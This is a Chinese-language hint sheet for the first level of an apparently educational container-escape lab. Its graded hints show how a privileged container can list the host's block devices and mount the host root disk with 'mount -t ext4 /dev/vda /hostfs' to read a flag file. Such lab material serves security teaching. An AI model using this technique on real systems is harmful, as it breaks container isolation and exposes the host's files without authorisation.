# 第 1 关 · 分级提示

一次只看一条，自己先动手。

<details>
<summary>提示 1 —— 先看看你能看到什么</summary>

`--privileged` 的容器能看到宿主机的块设备。在容器里跑：

```bash
ls -l /dev/ | grep -E 'vd|sd|nvme'
fdisk -l 2>/dev/null
cat /proc/partitions
```

你会看到像 `/dev/vda`、`/dev/sda` 或 `/dev/nvme0n1` 这样的磁盘。普通（非特权）容器里是**看不到**这些的——这本身就是一个「我是不是在特权容器里」的判断信号。
</details>

<details>
<summary>提示 2 —— 宿主机的文件系统就在那块磁盘上</summary>

容器自己的 `/` 是一层 overlay，不是宿主机的盘。但宿主机的根文件系统就在上一步看到的那块磁盘里。把它挂到容器的一个目录看看：

```bash
mkdir -p /hostfs
mount /dev/vda /hostfs        # 换成你看到的那块设备
ls /hostfs
```
</details>

<details>
<summary>提示 3 —— 挂载报错？多半是没指定文件系统类型</summary>

busybox 的 `mount`、或者让系统自己猜类型，常常会报 `permission denied` 或 `unknown filesystem`。明确告诉它类型就好（宿主机根分区一般是 `ext4`）：

```bash
mount -t ext4 /dev/vda /hostfs
```

不确定类型，可以先 `blkid /dev/vda` 看一眼。挂上以后，宿主机的整个文件系统就在 `/hostfs` 下了，flag 在 `/hostfs/opt/escape-lab/flags/01`。
</details>

<details>
<summary>我真的只想看答案</summary>

看 [`walkthrough.md`](walkthrough.md)，里面有完整命令和原理。
</details>
